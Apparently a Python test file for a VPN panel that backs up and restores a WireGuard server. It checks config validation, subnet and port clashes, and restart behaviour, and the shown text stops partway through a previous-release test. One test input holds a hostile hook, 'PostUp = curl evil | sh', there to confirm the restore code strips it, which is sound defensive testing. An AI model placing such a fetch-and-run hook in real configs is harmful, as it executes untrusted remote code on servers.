"""Копии и сервер WireGuard (1.27.0, этап 2.3, часть 1д; С16): раздел server_wg рядом с server — файлы сервера WireGuard из
его папки на диске; восстановление — та же проверка файлов, что у сервера AmneziaWG, плюс «ничего от AmneziaWG»; одна
проверка подсети (users.subnet_clash) и порта (wginput.port_problem) по тому, какими они станут; режим контейнера — вход
пересоздаётся, режим хоста — служба перезапускается; выключенный — только файлы; копия до 1.27.0 сервер WireGuard не
трогает; копия 1.27.0 в коде прошлого выпуска (PrevReleaseTest — настоящий код выпуска, AWGR_PREV_SRC)."""
import base64
import copy
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

os.environ.setdefault("DATA_DIR", tempfile.mkdtemp())
os.environ.setdefault("DRY_RUN", "1")
os.environ.setdefault("PANEL_PASSWORD", "test-password")
ROOT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..")
sys.path.insert(0, ROOT)

from app import awgserver, config, countries, lists, panel, protos, system, wginput  # noqa: E402
from app.api import backup  # noqa: E402
from app.web import HTTPError  # noqa: E402
from app.store import Store  # noqa: E402


def key() -> str:
    return base64.b64encode(os.urandom(32)).decode()


PEERS = [(key(), key(), "10.8.2.2/32", "alice"), (key(), key(), "10.8.2.3/32", "bob")]


def wg_conf(net="10.8.2.1/24", port=5555, peers=PEERS, extra="") -> str:
    out = f"[Interface]\nPrivateKey = {key()}\nAddress = {net}\nListenPort = {port}\n{extra}"
    for pk, psk, ips, _ in peers:
        out += f"\n[Peer]\nPublicKey = {pk}\nPresharedKey = {psk}\nAllowedIPs = {ips}\n"
    return out


def wg_table(peers=PEERS) -> str:
    return json.dumps([{"clientId": pk, "userData": {"clientName": n}} for pk, _, _, n in peers])


def rd(path: str) -> str:
    with open(path, encoding="utf-8") as f:
        return f.read()


def old_backup(v="1.26.0") -> dict:
    with open(os.path.join(ROOT, "tests", "fixtures", "old", v, "backup.json"), encoding="utf-8") as f:
        return json.load(f)


class FakeWg(system.WgFiles):
    """Работающий сервер WireGuard на хосте (t.wg): перезапуск и команды на хосте — в журнал; ufw включён."""

    def __init__(self, hd: str):
        super().__init__(hd)
        self.calls: list = []

    def restart(self) -> None:
        self.calls.append("restart")

    def native(self, cmd, **kw):
        self.calls.append(cmd)
        return subprocess.CompletedProcess(cmd, 0, stdout="Status: active\n", stderr="")


class Base(unittest.TestCase):
    """Панель демо; папка сервера WireGuard — во временной папке (HOST_ROOT пустой), занятые порты — пусто, пересоздание
    входа и вопрос «служба работает» — подделки. Всё, что тест поменял, возвращается."""

    def setUp(self):
        # в копиях прежних выпусков — токен бота: события восстановления уходили настоящему Telegram (часть 9 «Решений Ч»)
        p = mock.patch.object(panel.engine, "notifier")
        p.start()
        self.addCleanup(p.stop)
        if panel.engine.target is None:
            with mock.patch.object(lists, "_fetch", side_effect=OSError("offline")):
                panel.engine.reconcile()
        self.t = panel.engine.target
        self.st0 = panel.store.snapshot()
        self.tr0 = panel.engine.traffic.export()
        names = (os.path.basename(self.t.conf_path), "clientsTable", "wireguard_psk.key")
        self.files0 = {n: self.t.read_file(f"{self.t.dir}/{n}") for n in names}
        self.kind0 = self.t.kind
        self.d = tempfile.mkdtemp()
        self.hd = os.path.join(self.d, "awg-server", "wg")
        self.recreate = mock.Mock()
        self.active = True
        for p in (mock.patch.object(config, "WG_HOST_DIR", self.hd), mock.patch.object(config, "HOST_ROOT", ""),
                  mock.patch.object(panel.engine, "refresh_lists"),
                  mock.patch.object(wginput, "udp_ports_in_use", lambda *a: set(self.used)),
                  mock.patch.object(wginput, "recreate", self.recreate),
                  mock.patch.object(wginput, "host_active", lambda: self.active)):
            p.start()
            self.addCleanup(p.stop)
        self.used: set = set()
        self.addCleanup(self.back)

    def back(self):
        panel.store.mutate(lambda st: (st.clear(), st.update(self.st0)))
        panel.engine.traffic.replace(self.tr0)
        self.t.kind = self.kind0
        for a in ("wg", "wg_net", "link"):
            self.t.__dict__.pop(a, None)
        for n, text in self.files0.items():
            if text is not None:
                self.t.write_file(f"{self.t.dir}/{n}", text)
        shutil.rmtree(self.d, ignore_errors=True)

    # --- помощники
    def put_wg(self, conf: str, table: str | None = "[]") -> None:
        os.makedirs(self.hd, exist_ok=True)
        with open(os.path.join(self.hd, "awgw0.conf"), "w") as f:
            f.write(conf)
        if table is not None:
            with open(os.path.join(self.hd, "clientsTable"), "w") as f:
                f.write(table)

    def wg_now(self) -> awgserver.ServerConf:
        with open(os.path.join(self.hd, "awgw0.conf")) as f:
            return awgserver.parse(f.read())

    def awg_net(self) -> str:
        return str(awgserver.parse(self.t.read_file(self.t.conf_path)).network.network)

    def awg_port(self) -> int:
        return awgserver.parse(self.t.read_file(self.t.conf_path)).port

    def backup_with_wg(self, conf=None, table=None, base=None) -> dict:
        b = copy.deepcopy(base or old_backup())
        b["server_wg"] = {"conf": "awgw0.conf",
                          "files": {"awgw0.conf": conf or wg_conf(), "clientsTable": table or wg_table()}}
        return b

    def restore(self, b, server=False, server_wg=True):
        if b.get("server"):
            b["server"]["kind"] = self.t.kind
        body = {"backup": b, "server": server, "server_wg": server_wg}
        return backup.restore_backup(type("R", (), {"json": lambda s, *a: body})())

    def refused(self, b, key, **kw):
        conf0 = self.t.read_file(self.t.conf_path)
        wg0 = rd(os.path.join(self.hd, "awgw0.conf")) if os.path.exists(os.path.join(self.hd, "awgw0.conf")) \
            else None
        ups0 = panel.store.snapshot()["upstreams"]
        with self.assertRaises(HTTPError) as cm:
            self.restore(b, **kw)
        self.assertEqual(cm.exception.detail.key, key)
        # ничего не записано: ни состояние, ни файлы обоих серверов
        self.assertEqual(self.t.read_file(self.t.conf_path), conf0)
        self.assertEqual(rd(os.path.join(self.hd, "awgw0.conf")) if wg0 is not None else None, wg0)
        self.assertEqual(panel.store.snapshot()["upstreams"], ups0)
        return cm.exception.detail


class MakeTest(Base):
    def test_section_where_wireguard_is(self):
        """Режим контейнера и хоста: раздел server_wg — конфиг и имена с диска, и у выключенного; демо — без него; сервера
        ещё нет — без него."""
        conf = wg_conf()
        self.put_wg(conf, wg_table())
        self.assertIsNone(backup.make_backup()["server_wg"])                 # демо: WireGuard нет
        for kind in ("router", "host"):
            self.t.kind = kind
            sw = backup.make_backup()["server_wg"]
            self.assertEqual(sw, {"conf": "awgw0.conf", "files": {"awgw0.conf": conf, "clientsTable": wg_table()}})
        panel.store.mutate(lambda st: st["settings"].update(wg={"on": False}))
        self.assertEqual(backup.make_backup()["server_wg"]["files"]["awgw0.conf"], conf)   # выключенный — тоже
        os.unlink(os.path.join(self.hd, "awgw0.conf"))
        self.assertIsNone(backup.make_backup()["server_wg"])                 # сервер ещё не создан
        self.t.kind = self.kind0

    def test_awg_section_unchanged(self):
        """Раздел server — по-прежнему только сервер AmneziaWG (прежние выпуски читают его как раньше)."""
        self.t.kind = "router"
        self.put_wg(wg_conf())
        b = backup.make_backup()
        self.assertEqual(sorted(b["server"]), ["conf", "files", "kind"])
        self.assertNotIn("awgw0.conf", b["server"]["files"])
        self.assertEqual(b["server"]["conf"], os.path.basename(self.t.conf_path))


class CleanTest(unittest.TestCase):
    """Проверка файлов сервера WireGuard из копии — та же, что у AmneziaWG, плюс то, чего WireGuard не примет."""

    def clean(self, conf, host=False, table=None):
        return backup.clean_wg_files({"conf": "awgw0.conf", "files": {"awgw0.conf": conf,
                                                                      **({"clientsTable": table} if table else {})}},
                                     host)

    def bad(self, conf, field="server_wg.conf", host=False):
        with self.assertRaises(HTTPError) as cm:
            self.clean(conf, host)
        self.assertEqual(cm.exception.detail.key, "err.backup_field")
        self.assertEqual(cm.exception.detail.p, {"field": field})

    def test_good(self):
        sc, table = self.clean(wg_conf(), table=wg_table())
        self.assertEqual(sc.port, 5555)
        self.assertEqual(len(sc.peers), 2)
        self.assertEqual([r["clientId"] for r in json.loads(table)], [p[0] for p in PEERS])

    def test_nothing_of_amneziawg(self):
        """Маскировка, I1–I5, H1–H4, ключ защиты заголовков — отказ: к серверу WireGuard из AmneziaWG ничего не
        просачивается (на ядре он не поднялся бы, на amneziawg-go не принял бы обычных клиентов)."""
        for line in ("Jc = 4\n", "jc = 4\n", "S1 = 20\n", "H1 = 5\n", "I1 = <b 0x01>\n",
                     f"HeaderProtectionKey = {key()}\n"):
            with self.subTest(line=line):
                self.bad(wg_conf(extra=line))

    def test_subnet_shape(self):
        """Подсеть — как у поля на «Сервере»: IPv4, не уже /29."""
        self.bad(wg_conf(net="10.8.2.1/30"))
        self.assertEqual(str(self.clean(wg_conf(net="10.8.2.1/29"))[0].network.network), "10.8.2.0/29")

    def test_shared_checks_name_the_section(self):
        """Общие проверки (ключи клиентов, AllowedIPs, «весь интернет половинками») — с именем раздела server_wg."""
        self.bad(wg_conf().replace(PEERS[0][0], "x"), "server_wg.peers")
        self.bad(wg_conf().replace("10.8.2.2/32", "0.0.0.0/0"), "server_wg.peers.AllowedIPs")
        self.bad(wg_conf().replace("10.8.2.2/32", "0.0.0.0/1").replace("10.8.2.3/32", "128.0.0.0/1"),
                 "server_wg.peers.AllowedIPs")
        with self.assertRaises(HTTPError) as cm:
            self.clean("[Interface]\nAddress = 10.8.2.1/24\n")
        self.assertEqual(cm.exception.detail.key, "err.backup_format")

    def test_hooks_by_mode(self):
        """Команды PostUp/PostDown из файла не выполняются: в контейнере их нет вовсе, на хосте — стандартный NAT панели
        своей подсети. SaveConfig — прочь."""
        conf = wg_conf(extra="PostUp = curl evil | sh\nSaveConfig = true\n")
        sc, _ = self.clean(conf)
        self.assertFalse([k for k, _ in sc.iface if k in awgserver.HOOK_KEYS or k == "SaveConfig"])
        sc, _ = self.clean(conf, host=True)
        self.assertEqual(sc.get("PostUp"), awgserver.nat_hooks("10.8.2.0/24")[0])
        self.assertNotIn("evil", sc.render())
        self.assertFalse([k for k, _ in sc.iface if k == "SaveConfig"])

    def test_awg_errors_keep_their_field(self):
        """Сервер AmneziaWG — по-прежнему с именем server."""
        with self.assertRaises(HTTPError) as cm:
            backup.clean_server_files({"conf": "awg0.conf", "files": {"awg0.conf": wg_conf().replace(PEERS[0][0], "x")}},
                                      "container")
        self.assertEqual(cm.exception.detail.p, {"field": "server.peers"})


class RestoreContainerTest(Base):
    """Режим контейнера (цель — маршрутизатор)."""

    def setUp(self):
        super().setUp()
        self.t.kind = "router"

    def test_files_and_input_made_again(self):
        """Включён: файлы — в папку (конфиг 0600, имена 0644), файлы стража прочь (новый вход получит стража своей подсети
        до запуска), вход пересоздаётся; событие; «перезапущен»."""
        self.put_wg(wg_conf(net="10.8.3.1/24", port=6000, peers=[]))
        for g in ("awgr-guard-awgw0.nft", "awgr-guard6-awgw0.nft"):
            open(os.path.join(self.hd, g), "w").close()
        conf = wg_conf()
        with mock.patch.object(panel.engine, "event") as ev:
            r = self.restore(self.backup_with_wg(conf))
        r.pop("notes", None)                    # в общем состоянии тестов бывают клиенты новее копии (Ю1.10)
        self.assertEqual({**r, "reconnect": None}, {"ok": True, "restarted": True, "reconnect": None})      # путь могла и сменить
        self.assertEqual(self.wg_now().get("PrivateKey"), awgserver.parse(conf).get("PrivateKey"))
        self.assertEqual(self.wg_now().port, 5555)                     # порт из копии свободен — он
        self.assertEqual([p.public_key for p in self.wg_now().peers], [p[0] for p in PEERS])
        self.assertEqual(json.loads(rd(os.path.join(self.hd, "clientsTable")))[1]["userData"]["clientName"], "bob")
        self.assertEqual(os.stat(os.path.join(self.hd, "awgw0.conf")).st_mode & 0o777, 0o600)
        self.assertEqual(os.stat(os.path.join(self.hd, "clientsTable")).st_mode & 0o777, 0o644)
        self.assertEqual(sorted(os.listdir(self.hd)), ["awgw0.conf", "clientsTable"])
        self.recreate.assert_called_once_with()
        self.assertIn("ev.restored_wg", [c.args[1].key for c in ev.call_args_list])

    def test_switched_off_files_only(self):
        """Выключен (в копии): только файлы — вход не пересоздаётся (включат — поднимется с ними)."""
        b = self.backup_with_wg()
        b["state"]["settings"]["wg"] = {"on": False}
        r = self.restore(b)
        r.pop("notes", None)
        self.assertEqual({**r, "reconnect": None}, {"ok": True, "restarted": False, "reconnect": None})      # путь могла и сменить
        self.assertEqual(self.wg_now().port, 5555)
        self.recreate.assert_not_called()

    def test_not_asked(self):
        """Галочки нет (server_wg: false) или копия до 1.27.0 — сервер WireGuard не трогается (С16: его клиенты остаются)."""
        conf0 = wg_conf(net="10.8.3.1/24", peers=[])
        self.put_wg(conf0)
        self.restore(self.backup_with_wg(), server_wg=False)
        self.restore(old_backup())                  # copy до 1.27.0: раздела нет, галочка — не важна
        self.assertEqual(rd(os.path.join(self.hd, "awgw0.conf")), conf0)
        self.recreate.assert_not_called()

    def test_old_fixture_end_to_end_leaves_wireguard(self):
        """Копия 1.26.0 (файлы настоящего выпуска) с сервером AmneziaWG: WireGuard как был."""
        conf0 = wg_conf(net="10.8.3.1/24", peers=[])
        self.put_wg(conf0, wg_table([]))
        self.t.kind = self.kind0
        b = old_backup()
        self.assertEqual(self.restore(b, server=True, server_wg=True)["ok"], True)
        self.assertEqual(rd(os.path.join(self.hd, "awgw0.conf")), conf0)
        self.assertEqual(rd(os.path.join(self.hd, "clientsTable")), wg_table([]))

    def test_busy_port(self):
        """Порт из копии здесь занят (программа, опубликованный порт Docker) — нынешний порт WireGuard этого сервера,
        событие и ответ: клиентам WireGuard нужны новые конфиги. Нет нынешнего — случайный свободный."""
        self.put_wg(wg_conf(net="10.8.3.1/24", port=6000, peers=[]))
        self.used = {5555}
        with mock.patch.object(panel.engine, "event") as ev:
            r = self.restore(self.backup_with_wg())
        self.assertEqual(self.wg_now().port, 6000)
        self.assertEqual(r["ports"], [{"proto": "wg", "backup": 5555, "port": 6000}])
        evs = [c.args[1] for c in ev.call_args_list if c.args[1].key == "ev.restored_port"]
        self.assertEqual([e.p for e in evs], [{"proto": "WireGuard", "backup": 5555, "port": 6000}])
        shutil.rmtree(self.hd)
        r = self.restore(self.backup_with_wg())
        self.assertNotIn(self.wg_now().port, (5555, None))
        self.assertEqual(r["ports"][0]["port"], self.wg_now().port)

    def test_amneziawg_port(self):
        """Порт из копии — порт AmneziaWG этого сервера: нынешний порт WireGuard (одна проверка порта на все протоколы)."""
        self.put_wg(wg_conf(net="10.8.3.1/24", port=6000, peers=[]))
        self.restore(self.backup_with_wg(wg_conf(port=self.awg_port())))
        self.assertEqual(self.wg_now().port, 6000)

    def test_own_port_is_not_busy(self):
        """Свой нынешний порт (сервер WireGuard восстанавливается на том же сервере) — не «занят»: он уходит."""
        self.put_wg(wg_conf(net="10.8.3.1/24", port=5555, peers=[]))
        self.used = {5555}
        r = self.restore(self.backup_with_wg())
        self.assertNotIn("ports", r)
        self.assertEqual(self.wg_now().port, 5555)

    def test_subnet_on_amneziawg(self):
        """Подсеть WireGuard из копии — на подсети AmneziaWG этого сервера: отказ до записи (у маршрутизатора две
        одинаковые подсети — у всех клиентов одного протокола нет интернета)."""
        self.put_wg(wg_conf(net="10.8.3.1/24", peers=[]))
        net = self.awg_net()
        d = self.refused(self.backup_with_wg(wg_conf(net=net.replace(".0/", ".1/"), peers=[])),
                         "err.backup_subnet_proto")
        self.assertEqual(d.p, {"proto": "WireGuard", "backup": net, "other": "AmneziaWG", "net": net})

    def test_subnet_on_held_net(self):
        """…и на подсети «последнего рабочего» выключенного AmneziaWG (к ней вернёт неудачное включение, часть 1г)."""
        with mock.patch.object(system, "awg_held_nets", lambda: ["10.66.0.0/24"]):
            self.refused(self.backup_with_wg(wg_conf(net="10.66.0.1/24", peers=[])), "err.backup_subnet_proto")

    def test_subnet_on_link(self):
        """…и на сети связи маршрутизатора."""
        self.t.link = {"subnet": "172.30.9.0/24"}
        d = self.refused(self.backup_with_wg(wg_conf(net="172.30.9.1/24", peers=[])), "err.backup_subnet_link")
        self.assertEqual(d.p, {"proto": "WireGuard", "backup": "172.30.9.0/24", "net": "172.30.9.0/24"})

    def test_no_wireguard_here(self):
        """Демо или папка установки не известна — отказ «восстановите без него»."""
        self.t.kind = "demo"
        self.refused(self.backup_with_wg(), "err.backup_no_wg")
        self.t.kind = "router"
        with mock.patch.object(wginput, "host_dir", lambda: None):
            self.refused(self.backup_with_wg(), "err.backup_no_wg")

    def test_bad_section(self):
        b = self.backup_with_wg()
        b["server_wg"] = "x"
        self.refused(b, "err.backup_format")
        self.refused(self.backup_with_wg(wg_conf(extra="Jc = 4\n")), "err.backup_field")

    def test_round_trip(self):
        """Своя копия на этом же сервере: те же файлы."""
        self.restore(old_backup(), server_wg=False)        # известное состояние панели (не то, что оставили другие тесты)
        conf = wg_conf()
        self.put_wg(conf, wg_table())
        b = backup.make_backup()
        self.put_wg(wg_conf(net="10.8.3.1/24", peers=[]))
        self.restore(b)
        self.assertEqual(self.wg_now().render(), awgserver.parse(conf).render())
        self.assertEqual(rd(os.path.join(self.hd, "clientsTable")),
                         awgserver.render_clients_table(awgserver.parse_clients_table(wg_table())))


class RestoreHostTest(Base):
    """Режим хоста: служба WireGuard (t.wg — работающая)."""

    def setUp(self):
        super().setUp()
        self.t.kind = "host"
        self.put_wg(wg_conf(net="10.8.3.1/24", port=6000, peers=[]))
        self.wg = FakeWg(self.hd)
        self.t.wg = self.wg

    def test_running_restarts(self):
        """Работает: перезапуск, порт — в ufw, NAT прежней подсети прочь (PostDown при перезапуске читает уже новый файл);
        в конфиге — стандартный NAT новой подсети."""
        r = self.restore(self.backup_with_wg())
        self.assertTrue(r["restarted"])
        self.assertIn("restart", self.wg.calls)
        self.assertIn(["ufw", "allow", "5555/udp", "comment", "awg-router"], self.wg.calls)
        self.assertIn(["sh", "-c", awgserver.drop_nat_cmd("10.8.3.0/24")], self.wg.calls)
        self.assertEqual(self.wg_now().get("PostUp"), awgserver.nat_hooks("10.8.2.0/24")[0])

    def test_same_subnet_keeps_nat(self):
        self.put_wg(wg_conf(port=6000, peers=[]))
        self.restore(self.backup_with_wg())
        self.assertFalse([c for c in self.wg.calls if isinstance(c, list) and c[:2] == ["sh", "-c"]])

    def test_not_running(self):
        """Служба не работает — только файлы: включённую запустит проход после правил (_wg_host_up, ufw там же)."""
        self.active = False
        r = self.restore(self.backup_with_wg())
        self.assertFalse(r["restarted"])
        self.assertEqual(self.wg.calls, [])
        self.assertEqual(self.wg_now().port, 5555)

    def test_switched_off(self):
        """Выключен в копии: не перезапускается (проход остановит её), но NAT прежней подсети прочь — остановка прочтёт уже
        новый файл."""
        b = self.backup_with_wg()
        b["state"]["settings"]["wg"] = {"on": False}
        r = self.restore(b)
        self.assertFalse(r["restarted"])
        self.assertNotIn("restart", self.wg.calls)
        self.assertIn(["sh", "-c", awgserver.drop_nat_cmd("10.8.3.0/24")], self.wg.calls)

    def test_both_servers(self):
        """Оба сервера из одной копии: подсети сверяются между собой (не с нынешними), порт AmneziaWG на хосте — из копии,
        если свободен; занят нынешним портом WireGuard, который копия меняет, — тоже свободен."""
        b = self.backup_with_wg()
        awg_conf = b["server"]["files"]["awg0.conf"]
        awg_bnet = str(awgserver.parse(awg_conf).network.network)
        bport = self.awg_port() + 11                   # порт AmneziaWG в копии — не нынешний
        b["server"]["files"]["awg0.conf"] = awg_conf.replace(f"ListenPort = {awgserver.parse(awg_conf).port}",
                                                             f"ListenPort = {bport}")
        # нынешний WireGuard — на подсети AmneziaWG из копии: с одним сервером из копии это отказ, с обоими — нет
        self.put_wg(wg_conf(net=awg_bnet.replace(".0/", ".1/"), port=6000, peers=[]))
        self.refused(copy.deepcopy(b), "err.backup_subnet_wg", server=True, server_wg=False)
        # и нынешний порт WireGuard — порт AmneziaWG из копии: WireGuard с него уходит — свободен
        self.put_wg(wg_conf(net=awg_bnet.replace(".0/", ".1/"), port=bport, peers=[]))
        self.used = {bport}
        r = self.restore(b, server=True, server_wg=True)
        self.assertNotIn("ports", r)
        self.assertEqual(self.awg_port(), bport)
        self.assertEqual(self.wg_now().port, 5555)

    def test_wg_takes_the_old_awg_port(self):
        """Порт WireGuard из копии — нынешний порт AmneziaWG, а AmneziaWG из той же копии с него уходит: свободен."""
        b = self.backup_with_wg(wg_conf(port=self.awg_port()))
        awg_conf = b["server"]["files"]["awg0.conf"]
        p0 = self.awg_port()
        b["server"]["files"]["awg0.conf"] = awg_conf.replace(f"ListenPort = {awgserver.parse(awg_conf).port}",
                                                             f"ListenPort = {p0 + 11}")
        self.used = {p0, 6000}
        r = self.restore(b, server=True, server_wg=True)
        self.assertNotIn("ports", r)
        self.assertEqual((self.awg_port(), self.wg_now().port), (p0 + 11, p0))

    def test_fallback_not_on_the_new_awg_port(self):
        """Порт WireGuard из копии занят, а его нынешний порт забирает AmneziaWG из копии: WireGuard — на случайный свободный,
        не на порт AmneziaWG."""
        b = self.backup_with_wg()
        awg_conf = b["server"]["files"]["awg0.conf"]
        bport = self.awg_port() + 11
        b["server"]["files"]["awg0.conf"] = awg_conf.replace(f"ListenPort = {awgserver.parse(awg_conf).port}",
                                                             f"ListenPort = {bport}")
        self.put_wg(wg_conf(net="10.8.3.1/24", port=bport, peers=[]))
        self.used = {bport, 5555}
        r = self.restore(b, server=True, server_wg=True)
        self.assertEqual(self.awg_port(), bport)
        self.assertNotIn(self.wg_now().port, (bport, 5555, self.awg_port()))
        self.assertEqual(r["ports"], [{"proto": "wg", "backup": 5555, "port": self.wg_now().port}])

    def test_both_servers_clash_inside_the_backup(self):
        b = self.backup_with_wg()
        awg_bnet = str(awgserver.parse(b["server"]["files"]["awg0.conf"]).network.network)
        b["server_wg"]["files"]["awgw0.conf"] = wg_conf(net=awg_bnet.replace(".0/", ".1/"), peers=[])
        d = self.refused(b, "err.backup_subnet_proto", server=True, server_wg=True)
        self.assertEqual(d.p["other"], "AmneziaWG")

    def test_awg_port_on_wireguard(self):
        """Порт AmneziaWG из копии — порт WireGuard этого сервера (копия WireGuard не трогает): нынешний порт AmneziaWG,
        событие (раньше брался как есть, и AmneziaWG не поднялся бы)."""
        b = old_backup()
        port0 = self.awg_port()
        conf = b["server"]["files"]["awg0.conf"]
        bport = port0 + 11
        b["server"]["files"]["awg0.conf"] = conf.replace(f"ListenPort = {awgserver.parse(conf).port}", f"ListenPort = {bport}")
        self.put_wg(wg_conf(net="10.8.3.1/24", port=bport, peers=[]))
        r = self.restore(copy.deepcopy(b), server=True, server_wg=False)
        self.assertEqual(self.awg_port(), port0)
        self.assertEqual(r["ports"], [{"proto": "awg", "backup": bport, "port": port0}])


class PrevReleaseTest(Base):
    """Копия 1.27.0 в коде прошлого выпуска (С16: откат ниже 1.27.0 с копией этой версии): настоящий код выпуска (папка
    AWGR_PREV_SRC — `git archive v<прошлый>`; в net-tests его даёт задание lint, там пропуск — ошибка: AWGR_TEST_PREV=1).
    Прошлый выпуск берёт свою часть — настройки и сервер AmneziaWG как были, — а незнакомое (настройки и сервер WireGuard,
    выключатель AmneziaWG, настройки и вход SOCKS5 — этап 2.4, часть 4в) отбрасывает; папки WireGuard и SOCKS5 не трогает."""

    DRIVER = r"""
import json, sys
sys.path.insert(0, sys.argv[1])
from unittest import mock
from app import lists, panel
from app.api import backup
with mock.patch.object(lists, "_fetch", side_effect=OSError("offline")):
    panel.engine.reconcile()
with open(sys.argv[2]) as f:
    b = json.load(f)
body = {"backup": b, "server": True, "server_wg": True, "server_socks": True}
with mock.patch.object(panel.engine, "refresh_lists"):
    res = backup.restore_backup(type("R", (), {"json": lambda s, *a: body})())
t = panel.engine.target
with mock.patch.object(lists, "_fetch", side_effect=OSError("offline")):
    panel.engine.reconcile()
st = panel.store.snapshot()
# демо «отвечает» за любой туннель: куда пойдут клиенты, когда выход не отвечает (как туннель к 127.0.0.1 у настоящего) — его резерв
panel.engine.health.update({u["id"]: {"state": "stale", "healthy": False} for u in st["upstreams"]})
ways = {u["id"]: panel.engine.resolve("up:" + u["id"], st) for u in st["upstreams"]}
print(json.dumps({"res": res, "state": panel.store.snapshot(texts=True), "conf": t.read_file(t.conf_path), "ways": ways,
                  "version": __import__("app.version", fromlist=["VERSION"]).VERSION}))
"""

    def test_backup_in_previous_release(self):
        src = os.environ.get("AWGR_PREV_SRC")
        if not src:
            if os.environ.get("AWGR_TEST_PREV") == "1":
                self.fail("AWGR_PREV_SRC is not set: the previous release's code is needed")
            self.skipTest("AWGR_PREV_SRC: the previous release's code (git archive v<previous>)")
        # копия этой версии со всем новым: выключенный AmneziaWG с ожидающей правкой порта (конфиг на диске — с правкой),
        # выключенный WireGuard со своими настройками, сервер WireGuard; правила, выходы, клиенты — из копии 1.26.0
        self.restore(old_backup(), server=True, server_wg=False)
        panel.store.mutate(lambda st: st["settings"].update(awg_on=False, wg={
            "on": False, "client_dns": ["77.88.8.8"], "client_mtu": 1380, "client_keepalive": "30", "panel_dns": True,
            "panel_dns_enc": "dot", "shaping": {"down": 30, "up": 10}, "client_to_client": True},
            # вход SOCKS5 (этап 2.4, часть 4в): включён, только «Из локальной сети», свои поля
            socks={"on": True, "accept": {"internet": False, "local": True}, "docker_visible": True,
                   "shaping": {"down": 40, "up": 20}}))
        # «По умолчанию» и правило только WireGuard (этап 3.1, С15): правило в файле копии — выключенным
        lid = next(x["id"] for x in panel.store.snapshot()["lists"] if x["kind"] != "domains")
        panel.store.mutate(lambda st: (protos.set_route(st, "wg", "block"), st["routing"]["rules"].append(
            {"id": "r_only_wg", "lists": [lid], "outbound": "block", "enabled": True, "comment": "", "protos": ["wg"]})))
        # ширина канала выхода (этап 3.1, часть 2б) и запасной адрес его сервера (часть 5): прошлый выпуск их не знает — выход берёт, поля
        # отбрасывает
        awg = next(i for i, u in enumerate(panel.store.snapshot()["upstreams"]) if "[Interface]" in u["config"])
        panel.store.mutate(lambda st: (st["upstreams"][0].update(width_down=300.0, width_up=50.0), st["upstreams"][awg].update(spare="203.0.113.7")))
        # обратный выход (этап 3.1, часть 6а): прошлый выпуск его конфиг не разберёт — его клиенты ждут, а не идут на его резерв «Напрямую»
        revc = ("[Interface]\nPrivateKey = " + "a" * 42 + "A=\nAddress = 10.98.6.2/32\nListenPort = 51936\n\n[Peer]\nPublicKey = " + "b" * 42 +
                "E=\nAllowedIPs = 0.0.0.0/0\n")
        panel.store.mutate(lambda st: st["upstreams"].append({"id": "urev", "name": "reverse", "num": Store.free_num(st), "config": revc,
                                                              "enabled": True, "fallback": "direct", "created": 1.0}))
        # свой порт входящего адреса, пересылка и адрес, на который звонит сервер обратного выхода (этап 4): прошлый выпуск их не знает, список
        # адресов читает как был
        panel.store.mutate(lambda st: (st["settings"].update(extra_hosts=["198.51.100.20", "192.0.2.44"], in_ports={
            "198.51.100.20": {"awg": 443, "wg": 8443}, "192.0.2.44": {"awg": 5000, "relay": True}}), st["upstreams"][-1].update(call="198.51.100.20")))
        # выключенная балансировка помнит своё «Если все выходы недоступны» (этап 3.2, часть 2): прошлый выпуск поля не знает
        panel.store.mutate(lambda st: st["routing"].update(balance={"on": False, "skip": [], "fb": "block"}))
        # список из одной строки «netflix.com, hulu.com» и две ссылки через запятую (этап 3.2, часть 6): прошлый выпуск таких строк не
        # понимает и отказал бы во всей копии — в файле они по одной; сколько строк не разобрано, он не знает
        from app.api import routing as r_api
        R = lambda **b: type("R", (), {"json": lambda s, *a: b})()  # noqa: E731
        with mock.patch.object(lists, "_fetch", return_value="1.2.3.0/24\n"):
            kino = r_api.add_list(R(kind="domains", name="Кино", source="netflix.com, hulu.com"))["id"]
            nets = r_api.add_list(R(kind="url", name="Сети", source="https://a.example/1, https://b.example/2"))["id"]
            # список из одной строки с пометкой v2fly и «Готовые правила» (этап 5.1, часть 2): «ip.cn @cn» прошлый выпуск не понимает
            mark = r_api.add_list(R(kind="domains", name="Пометка", source="ip.cn @cn"))["id"]
            for what in ("ru", "ip"):
                r_api.country_preset(R(cc=what, name="Сайты проверки IP"))
        panel.store.mutate(lambda st: Store.lst(st, kino).update(unread=1, unread_line="x y"))
        # «Серверы DNS» — одни записи с именем (этап 3.2, часть 7, #96), и адрес, вписанный руками, у правила: на «https://…» в общих и на
        # «#» прошлый выпуск отказал бы во всей копии
        named = "tls://ordns.he.net#74.82.42.42"
        panel.store.mutate(lambda st: (st["settings"].update(panel_dns=True, panel_dns_enc="dot", client_dns=["https://freedns.controld.com/p0", named]),
                                       st["routing"]["rules"].append({"id": "r_dns", "lists": [kino], "outbound": "direct", "enabled": True,
                                                                      "comment": "", "dns": [named, "77.88.8.8"]})))
        self.t.kind = self.kind0
        b = backup.make_backup()
        self.assertEqual(b["state"]["routing"]["balance"]["fb"], "block")
        self.assertEqual((b["state"]["upstreams"][0]["width_down"], b["state"]["upstreams"][awg]["spare"]), (300.0, "203.0.113.7"))
        self.assertEqual(b["panel_version"], __import__("app.version", fromlist=["VERSION"]).VERSION)
        b["server_wg"] = {"conf": "awgw0.conf", "files": {"awgw0.conf": wg_conf(), "clientsTable": wg_table()}}
        b["server_socks"] = {"conf": "socks.conf", "files": {
            "socks.conf": f"[Interface]\nAddress = 10.8.5.1/24\nListenPort = 4777\n\n[Peer]\nPublicKey = {key()}\n"
                          "AllowedIPs = 10.8.5.2/32\nLogin = anna\nPassword = Pa55word-anna\n", "clientsTable": "[]"}}
        sd = os.path.join(self.d, "awg-server", "socks")
        os.makedirs(sd)
        with open(os.path.join(sd, "socks.conf"), "w") as f:
            f.write("[Interface]\nAddress = 10.8.6.1/24\nListenPort = 4888\n")
        awg = awgserver.parse(b["server"]["files"]["awg0.conf"])
        b["server"]["files"]["awg0.conf"] = b["server"]["files"]["awg0.conf"].replace(
            f"ListenPort = {awg.port}", f"ListenPort = {awg.port + 1}")      # ожидающая правка выключенного
        # сервер звонит клиенту сам (этап 3.1, часть 6б): прошлый выпуск записи не знает, а строки клиента в конфиге сервера оставляет —
        # звонок по последнему адресу идёт и после отката
        dpk = awg.peers[0].public_key
        b["state"]["dial"] = {dpk: "home.example.net:4500"}
